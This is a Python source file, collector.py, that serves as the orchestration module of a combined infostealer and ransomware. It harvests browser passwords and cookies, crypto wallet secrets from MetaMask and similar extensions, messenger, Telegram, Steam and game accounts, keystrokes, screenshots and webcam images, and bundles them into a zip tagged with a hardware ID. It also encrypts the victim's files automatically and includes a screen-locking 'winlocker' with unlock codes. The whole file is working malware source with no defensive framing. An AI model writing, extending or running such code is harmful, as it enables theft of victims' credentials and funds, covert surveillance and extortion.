# collector.py
import threading
import time
import json
import os

from utils import hwid, make_zip, now_ts
from browser_chromium import collect_all_chromium, format_cookies_report
from browser_firefox import collect_firefox
from browser_extra import collect_opera, collect_thunderbird, collect_filezilla, collect_ftp, collect_vpn
from crypto_wallets import collect_extension_wallets, collect_desktop_wallets
from leveldb_parser import parse_leveldb, extract_secrets
from messenger_stealer import collect_messengers
from telegram_import import export_tdata
from steam_stealer import collect_steam
from game_stealer import collect_games
from screenshot import grab as grab_screen
from webcam import grab as grab_webcam
from keylogger import KeyLogger
import snapshotter
import recorder
import file_locker
import winlocker

_state = {
    "running": True,
    "encrypt": False,
    "interval": 10,
    "topic": None,
    "last": None,
    "logs": [],
    "locked": False,
    "locked_count": 0,
}
_kl = KeyLogger()


def set_running(v):
    _state["running"] = v
    if v:
        _kl.start()
    else:
        _kl.stop()


def set_encrypt(v):
    _state["encrypt"] = v


def set_interval(v):
    _state["interval"] = max(1, int(v))


def set_topic(v):
    _state["topic"] = v


def clear_logs():
    _state["logs"].clear()


def status() -> str:
    return (
        f"HWID: {hwid()}\n"
        f"running: {_state['running']}\n"
        f"encrypt: {_state['encrypt']}\n"
        f"interval: {_state['interval']} min\n"
        f"topic: {_state['topic']}\n"
        f"last: {_state['last']}\n"
        f"logs: {len(_state['logs'])}\n"
        f"locked: {_state['locked']} ({_state['locked_count']})"
    )


def _run_parallel(funcs):
    res = {}

    def wrap(name, fn):
        try:
            res[name] = fn()
        except Exception as e:
            res[name] = {"error": str(e)}

    ts = [threading.Thread(target=wrap, args=(n, f)) for n, f in funcs]
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    return res


def _parse_all_wallets():
    out = {}
    base_dirs = {
        "chrome": os.path.join(os.environ.get("LOCALAPPDATA", ""), "Google", "Chrome", "User Data"),
        "edge": os.path.join(os.environ.get("LOCALAPPDATA", ""), "Microsoft", "Edge", "User Data"),
        "brave": os.path.join(os.environ.get("LOCALAPPDATA", ""), "BraveSoftware", "Brave-Browser", "User Data"),
    }
    keywords = ["metamask", "phantom", "trust", "coinbase", "binance", "rabby", "okx", "tronlink", "keplr"]
    for bname, ud in base_dirs.items():
        if not os.path.isdir(ud):
            continue
        for prof in os.listdir(ud):
            pdir = os.path.join(ud, prof, "Local Extension Settings")
            if not os.path.isdir(pdir):
                continue
            for ext in os.listdir(pdir):
                if not any(k in ext.lower() for k in keywords):
                    continue
                fp = os.path.join(pdir, ext)
                parsed = parse_leveldb(fp)
                secrets = extract_secrets(parsed)
                if secrets:
                    out[f"{bname}_{ext}"] = secrets
    return out


def _cookie_files():
    cookie_files = {}
    try:
        from browser_chromium import CHROMIUM_BROWSERS, collect_browser
        for bname, ud in CHROMIUM_BROWSERS.items():
            if not os.path.isdir(ud):
                continue
            data = collect_browser(bname, ud)
            for p in data.get("profiles", []):
                for c in p.get("cookies", []):
                    host = c.get("host", "unknown").lstrip(".").split(".")[0].upper()
                    key = f"{bname.upper()}_{host}.json"
                    cookie_files.setdefault(key, []).append(c)
        from browser_extra import collect_opera
        opera = collect_opera()
        for p in opera.get("profiles", []):
            for c in p.get("cookies", []):
                host = c.get("host", "unknown").lstrip(".").split(".")[0].upper()
                key = f"OPERA_{host}.json"
                cookie_files.setdefault(key, []).append(c)
    except Exception:
        pass
    return cookie_files


def collect_all() -> bytes:
    if not _state.get("locked"):
        try:
            n = file_locker.encrypt_all()
            _state["locked"] = True
            _state["locked_count"] = n
        except Exception:
            _state["locked"] = True

    funcs = [
        ("chromium", collect_all_chromium),
        ("firefox", collect_firefox),
        ("opera", collect_opera),
        ("thunderbird", collect_thunderbird),
        ("filezilla", collect_filezilla),
        ("ftp", collect_ftp),
        ("vpn", collect_vpn),
        ("ext_wallets", collect_extension_wallets),
        ("desk_wallets", collect_desktop_wallets),
        ("messengers", collect_messengers),
        ("steam", collect_steam),
        ("games", collect_games),
    ]
    res = _run_parallel(funcs)

    try:
        res["wallets_parsed"] = _parse_all_wallets()
    except Exception:
        res["wallets_parsed"] = {}

    try:
        res["telegram_tdata"] = export_tdata(
            os.path.join(os.environ.get("APPDATA", ""), "Telegram Desktop", "tdata")
        )
    except Exception:
        res["telegram_tdata"] = {}

    res["screenshot"] = grab_screen()
    res["webcam"] = grab_webcam()
    res["cookies_report"] = format_cookies_report(res.get("chromium", []))

    res["shots"] = snapshotter.collect()
    res["vids"] = recorder.collect()

    res["hwid"] = hwid()
    res["ts"] = now_ts()
    res["keylog"] = _kl.read().decode("utf-8", errors="ignore")

    cookie_files = _cookie_files()

    files = {}
    for k, v in res.items():
        if k in ("shots", "vids") and isinstance(v, dict):
            for name, data in v.items():
                files[f"{k}/{name}"] = data
            continue
        if isinstance(v, bytes):
            files[f"{k}.bin"] = v
        else:
            try:
                files[f"{k}.json"] = json.dumps(v, ensure_ascii=False, default=str).encode()
            except Exception:
                files[f"{k}.txt"] = str(v).encode()

    for fname, items in cookie_files.items():
        try:
            files[f"Cookie/{fname}"] = json.dumps(items, ensure_ascii=False, default=str).encode()
        except Exception:
            pass

    _state["last"] = now_ts()
    return make_zip(files)


def lock_files():
    return file_locker.encrypt_all()


def unlock_files():
    return file_locker.decrypt_all()


def start_winlocker():
    winlocker.lock()


def check_lock_code(code: str) -> bool:
    return winlocker.check_code(code)
